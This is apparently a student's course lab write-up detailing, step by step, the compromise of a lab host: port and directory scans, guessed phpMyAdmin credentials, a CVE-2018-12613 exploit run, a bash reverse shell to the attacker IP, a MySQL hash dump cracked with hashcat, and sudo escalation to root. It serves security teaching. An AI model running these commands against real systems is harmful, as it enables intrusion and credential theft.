# SEC-335 Lab 10.2 - nancurunir.shire.org

> **Target:** nancurunir.shire.org  
> **Analyst:** Wu  
> **Course:** SEC335  
> **Date:** March 2026  
> **Working Directory:** `~/sec335/week10/nancurunir/`

---

## 📋 Table of Contents

- [Target Information](#-target-information)
- [Step 1 — DNS Resolution](#-step-1--dns-resolution)
- [Step 2 — Port Scanning](#-step-2--port-scanning)
- [Step 3 — Homepage Reconnaissance](#-step-3--homepage-reconnaissance)
- [Step 4 — Directory Enumeration](#-step-4--directory-enumeration)
- [Step 5 — phpMyAdmin Version Confirmation](#-step-5--phpmyadmin-version-confirmation)
- [Step 6 — Credential Discovery](#-step-6--credential-discovery)
- [Step 7 — Exploit Research](#-step-7--exploit-research)
- [Step 8 — Remote Code Execution (RCE) — Proof of Concept](#-step-8--remote-code-execution-rce--proof-of-concept)
- [Step 9 — Reverse Shell](#-step-9--reverse-shell)
- [Step 10 — TTY Upgrade](#-step-10--tty-upgrade)
- [Step 11 — MySQL Hash Dump](#-step-11--mysql-hash-dump)
- [Step 12 — Hash Cracking with Hashcat](#-step-12--hash-cracking-with-hashcat)
- [Step 13 — Switch to gandalf System User](#-step-13--switch-to-gandalf-system-user)
- [Step 14 — User Flag](#-step-14--user-flag)
- [Step 15 — Sudo Enumeration](#-step-15--sudo-enumeration)
- [Step 16 — Escalate to Root](#-step-16--escalate-to-root)
- [Step 17 — Root Flag](#-step-17--root-flag)
- [Credentials Summary](#-credentials-summary)
- [Flags Captured](#-flags-captured)
- [Reflection](#-reflection)

---

## 🎯 Target Information

| Field | Value |
|-------|-------|
| Hostname | nancurunir.shire.org |
| Target IP | 10.0.5.28 |
| Attacker IP | 10.0.17.24 (Kali Linux) |
| DNS Server | 10.0.5.22 (internal lab DNS) |

---

## 🔍 Step 1 — DNS Resolution

**Why:** The target is on an internal lab network. External DNS would not resolve it correctly. The internal DNS server at 10.0.5.22 was used to get the correct IP address for the target.

**Command:**
```bash
nslookup nancurunir.shire.org 10.0.5.22
```

**Expected Result:** The query returns the correct internal IP address for nancurunir.shire.org.

**Actual Result:** `10.0.5.28` confirmed.

**Screenshot:**

<img width="397" height="148" alt="image" src="https://github.com/user-attachments/assets/db32a309-ff4b-4f9c-9a26-aad5be4a381c" />

---

## 🔍 Step 2 — Port Scanning

**Why:** nmap with `-sV` performs a service version scan to identify which ports are open and what software is running on them. This defines the attack surface available on the target.

**Command:**
```bash
nmap -sV 10.0.5.28
```

**Expected Result:** One or more open ports with service version banners.

**Actual Result:** Only port 80/tcp was open, running Apache httpd 2.4.52 on Ubuntu. No SSH or other management services were exposed.

| Open Port | Service / Version |
|-----------|-------------------|
| 80/tcp | Apache httpd 2.4.52 (Ubuntu) |

**Screenshot:**

<img width="684" height="179" alt="image" src="https://github.com/user-attachments/assets/6d8cefcf-1a60-411e-b10f-c4f9201a538c" />

---

## 🌐 Step 3 — Homepage Reconnaissance

**Why:** Before running any tools, manually reviewing the target's web page can reveal usernames, password hints, or other OSINT that automated tools would miss.

**Action:** Browsed to `http://10.0.5.28/` in the browser.

**Expected Result:** Some kind of web application or landing page with useful information.

**Actual Result:** A "Gandalf Bio" page. The page text referenced Gandalf's preferred weapons — wizard staff, glamdring, and narya. An animated GIF was named `shallnotpass.gif`. This gave a clear username (`gandalf`) and several strong password candidates.

**Password list built from page:**

- glamdring
- narya
- shallnotpass
- wizardstaff
- gandalf
- youshallnotpass
- middleearth

**Saved to:** `~/sec335/week10/nancurunir/passwords.txt`

**Screenshot:**

<img width="1153" height="483" alt="image" src="https://github.com/user-attachments/assets/4de4beee-1677-4b0a-84d8-3ece5951942c" />

---

## 📁 Step 4 — Directory Enumeration

**Why:** dirb brute-forces web directories using a wordlist to find hidden pages or admin panels not linked from the main page. The `-r` flag disables recursive scanning and `-o` saves the output to a file.

**Command:**
```bash
dirb http://10.0.5.28/ /usr/share/wordlists/dirb/common.txt -r -o dirb-common.txt
```

**Expected Result:** Discovery of one or more hidden directories or admin panels.

**Actual Result:** dirb found `/phpmyadmin/` — a database administration panel.

**Screenshot:**

<img width="713" height="355" alt="image" src="https://github.com/user-attachments/assets/c2ada997-904a-4c10-85d6-bcc064a10da5" />

---

## 🔐 Step 5 — phpMyAdmin Version Confirmation

**Why:** Confirming the exact version of phpMyAdmin is critical for identifying the correct exploit. Version information was visible on the login page.

**Action:** Browsed to `http://10.0.5.28/phpmyadmin/`

**Expected Result:** A phpMyAdmin login page with version information.

**Actual Result:** phpMyAdmin 4.8.1 confirmed. This version is known to be vulnerable to CVE-2018-12613 (authenticated RCE).

**Screenshot:**

<img width="756" height="241" alt="image" src="https://github.com/user-attachments/assets/b160de74-7add-4c4d-95c8-71b81e3400d5" />

---

## 🔑 Step 6 — Credential Discovery

**Why:** With a username (`gandalf`) and password candidates from the homepage, manual testing against the phpMyAdmin login was performed. Hydra was not reliable here because phpMyAdmin uses CSRF tokens, which caused Hydra to report false positives on every password in the list.

**Action:** Manually tested each password from `passwords.txt` at the phpMyAdmin login page.

**Expected Result:** One of the homepage-derived passwords would grant access.

**Actual Result:** `gandalf:shallnotpass` was valid. Login succeeded.

| Field | Value |
|-------|-------|
| Username | gandalf |
| Password | shallnotpass |
| Service | phpMyAdmin 4.8.1 |

**Screenshot:**

<img width="1143" height="753" alt="image" src="https://github.com/user-attachments/assets/ae3fed37-bcbc-43f6-829c-45fe897441b0" />

---

## 🔬 Step 7 — Exploit Research

**Why:** searchsploit searches the local ExploitDB database for known vulnerabilities matching the software and version. The `-m` flag copies the exploit file to the current working directory for use.

**Commands:**
```bash
searchsploit phpmyadmin 4.8
searchsploit -m 50457
```

**Expected Result:** A known, working exploit for phpMyAdmin 4.8.1.

**Actual Result:** Exploit 50457.py found — phpMyAdmin 4.8.1 Remote Code Execution (CVE-2018-12613). This exploit works by injecting PHP code into the session file via a crafted SQL query, then triggering execution by including the session file through a URL parameter.

| Field | Value |
|-------|-------|
| CVE | CVE-2018-12613 |
| ExploitDB ID | 50457 |
| Type | Authenticated RCE |
| Severity | Critical |

**Screenshot:**

<img width="753" height="240" alt="image" src="https://github.com/user-attachments/assets/9bb669e1-3d0c-4f5c-98ff-abeace34fa2e" />

---

## 💻 Step 8 — Remote Code Execution (RCE) — Proof of Concept

**Why:** Before launching a full reverse shell, a simple `whoami` command was used to confirm the exploit actually works and to identify what user the web server runs as.

**Command:**
```bash
python3 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass whoami
```

**Expected Result:** The command executes on the target and returns the web server user identity.

**Actual Result:** `www-data` — RCE confirmed.

**Screenshot:**

<img width="681" height="151" alt="image" src="https://github.com/user-attachments/assets/a251ece3-1d7b-41ad-8d1f-fdcfc2059e2f" />

---

## 🔓 Step 9 — Reverse Shell

**Why:** The netcat listener waits for an incoming connection. The exploit delivers a bash reverse shell payload that connects back to the Kali machine, giving a full interactive shell on the target.

**Terminal 1 — Kali (start listener):**
```bash
nc -lvnp 4444
```

**Terminal 2 — Kali (trigger reverse shell):**
```bash
python3 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass "bash -c 'bash -i >& /dev/tcp/10.0.17.24/4444 0>&1'"
```

**Expected Result:** A shell session connects back to the nc listener as `www-data`.

**Actual Result:** Reverse shell received. Now operating as `www-data` on nancurunir.

**Screenshot:**

<img width="790" height="132" alt="image" src="https://github.com/user-attachments/assets/b601e8ef-6eea-4ce8-89a4-acd2802d4863" />

---

## 🔧 Step 10 — TTY Upgrade

**Why:** The raw reverse shell has no TTY, which means commands like `su` will hang indefinitely because they cannot display a password prompt. Spawning a PTY with Python fixes this and gives a proper interactive terminal.

**Command (run inside the reverse shell):**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Expected Result:** The shell prompt upgrades to a proper bash prompt, allowing interactive commands like `su`.

**Actual Result:** TTY upgraded successfully.

**Screenshot:**

<img width="420" height="87" alt="image" src="https://github.com/user-attachments/assets/ae8472ef-62d1-4c49-9c6c-76d6b1f74514" />

---

## 🗄️ Step 11 — MySQL Hash Dump

**Why:** The phpMyAdmin credentials also worked for direct MySQL CLI access. Dumping the `mysql.user` table extracts password hashes for all database users including root. These can be cracked offline without triggering any login lockouts.

**Command:**
```bash
mysql -u gandalf -pshallnotpass -e "SELECT User, Host, authentication_string FROM mysql.user;"
```

**Expected Result:** A table of MySQL users and their hashed passwords.

**Actual Result:** The root account hash was returned:

| Field | Value |
|-------|-------|
| MySQL User | root |
| Hash | 2B72EB4F3B82A23BA9987F76675B83FE9FE8DDC8 |
| Hash Type | MySQL 4.1+ double SHA1 (hashcat mode 300) |

> **Note:** The hash appeared with a leading `*` in the output. That must be stripped before passing it to hashcat or it will throw a token length exception.

**Screenshot:**

<img width="420" height="240" alt="image" src="https://github.com/user-attachments/assets/35666c8d-39da-4d78-9dd8-0e596bbf2431" />

---

## 🔨 Step 12 — Hash Cracking with Hashcat

**Why:** Hashcat mode 300 is specifically designed for MySQL 4.1+ double SHA1 hashes. rockyou.txt is the standard large password wordlist used for offline cracking. The `--show` flag is used to display results already cached in hashcat's potfile without re-running the full crack.

**Commands:**
```bash
echo "2B72EB4F3B82A23BA9987F76675B83FE9FE8DDC8" > ~/sec335/week10/nancurunir/root.hash
hashcat -m 300 ~/sec335/week10/nancurunir/root.hash /usr/share/wordlists/rockyou.txt
hashcat -m 300 ~/sec335/week10/nancurunir/root.hash /usr/share/wordlists/rockyou.txt --show
```

**Expected Result:** The hash cracks to a readable plaintext password.

**Actual Result:** `gandalfthewhite`

**Screenshot:**

<img width="688" height="457" alt="image" src="https://github.com/user-attachments/assets/f96080a1-469a-448f-a7a4-ff135729de34" />

---

## 👤 Step 13 — Switch to gandalf System User

**Why:** The cracked MySQL root password was also the system password for the `gandalf` Linux user — a credential reuse vulnerability. `su` switches the session from `www-data` to `gandalf`, giving access to gandalf's home directory and elevated permissions.

**Commands (run inside the reverse shell):**
```bash
su gandalf
Password: gandalfthewhite
```

**Expected Result:** Successful user switch to gandalf.

**Actual Result:** Switch succeeded. Now operating as `gandalf` on nancurunir.

**Screenshot:**

<img width="684" height="258" alt="image" src="https://github.com/user-attachments/assets/2ff1688d-2e6a-434a-a51f-68fae353f52b" />

---

## 🚩 Step 14 — User Flag

**Why:** The lab requires capturing the user flag from gandalf's home directory as proof of user-level compromise.

**Command:**
```bash
cat /home/gandalf/user-flag.txt
```

**Expected Result:** A UUID-format flag string.

**Actual Result:**
```
82745644-c7f3-4250-acba-aa453abb2249
```

**Screenshot:**

<img width="352" height="62" alt="image" src="https://github.com/user-attachments/assets/1e6ff905-ed4a-44e9-a932-e8efdb3d3cbb" />

---

## 🔐 Step 15 — Sudo Enumeration

**Why:** `sudo -l` lists the commands the current user is allowed to run with elevated privileges. This is a standard privilege escalation check — broad sudo rights can lead directly to root access.

**Command:**
```bash
sudo -l
```

**Expected Result:** Either no sudo access, or specific limited commands allowed.

**Actual Result:** `(ALL : ALL) ALL` — gandalf can run every command as any user with no restrictions, effectively granting root.

> **Note:** The output included the warning `sudo: unable to resolve host nancurunir: Temporary failure in name resolution`. This is a benign DNS misconfiguration on the target machine itself and does not affect sudo functionality.

**Screenshot:**

<img width="685" height="226" alt="image" src="https://github.com/user-attachments/assets/3b923038-b8c7-4b3c-8b95-640b4a3b10fd" />

---

## 👑 Step 16 — Escalate to Root

**Why:** Since gandalf has unrestricted sudo access, `sudo su` spawns a root shell with no password required.

**Command:**
```bash
sudo su
```

**Expected Result:** A root shell on nancurunir.

**Actual Result:** `root@nancurunir` — full root access achieved.

**Screenshot:**

<img width="681" height="102" alt="image" src="https://github.com/user-attachments/assets/b3ad2ac1-4ac9-421b-9c86-c2f5846cec04" />

---

## 🚩 Step 17 — Root Flag

**Why:** The lab requires capturing the root flag from the root home directory as final proof of full system compromise.

**Command:**
```bash
cat /root/root-flag.txt
```

**Expected Result:** A UUID-format flag string.

**Actual Result:**
```
22815793-a31c-42e5-ab46-a42241152c26
```

**Screenshot:**

<img width="578" height="92" alt="image" src="https://github.com/user-attachments/assets/81d31fae-2553-4778-aca0-277ee4f66601" />

---

## 🔑 Credentials Summary

| Username | Password | Service |
|----------|----------|---------|
| gandalf | shallnotpass | phpMyAdmin 4.8.1 + MySQL |
| root (MySQL) | gandalfthewhite | MySQL / Linux su |

---

## 🚩 Flags Captured

| Flag | Value |
|------|-------|
| User Flag | 82745644-c7f3-4250-acba-aa453abb2249 |
| Root Flag | 22815793-a31c-42e5-ab46-a42241152c26 |

---

## 💡 Reflection

This lab was a good end-to-end walkthrough of a realistic attack chain against a web-facing target. A few things stood out to me during this lab that I want to carry forward.

Hydra false positives on phpMyAdmin was something I did not expect going in. I assumed Hydra would reliably tell me if a password worked or not, but the CSRF token on the login form made every attempt look like a success. This was a good reminder that tool output is not always ground truth — manual verification is necessary, especially against web login forms that have anti-automation protections built in.

The TTY issue with `su` was something I ran into directly in this lab. When I tried `su gandalf` inside the raw reverse shell, it just hung and nothing happened. I had to cancel it and run the Python PTY upgrade first before `su` would display the password prompt. This is now something I will do automatically every time I get a reverse shell before trying any interactive commands.

Stripping the `*` from MySQL hashes was a small but important detail. The first time I ran hashcat it threw a token length exception because the asterisk was still in the hash file. Once it was removed it cracked quickly. This is a detail that is easy to miss and easy to fix once you know it.

Credential reuse across services is what allowed escalation from `www-data` all the way to root. The phpMyAdmin password got us in the door, the MySQL hash gave us `gandalfthewhite`, and that same password worked on the Linux system account. Each credential found should always be tested against every other accessible service and user account.

Checking sudo permissions should always be one of the first things done after getting a shell. In this case, `sudo -l` immediately revealed that gandalf had full unrestricted access, making the path to root trivial. In a real engagement this would be a critical finding.

Overall this lab reinforced the importance of OSINT from the target itself — the homepage gave us everything we needed to get started. The technical exploitation came after, but the credential discovery came directly from looking at what the target was publicly showing.

---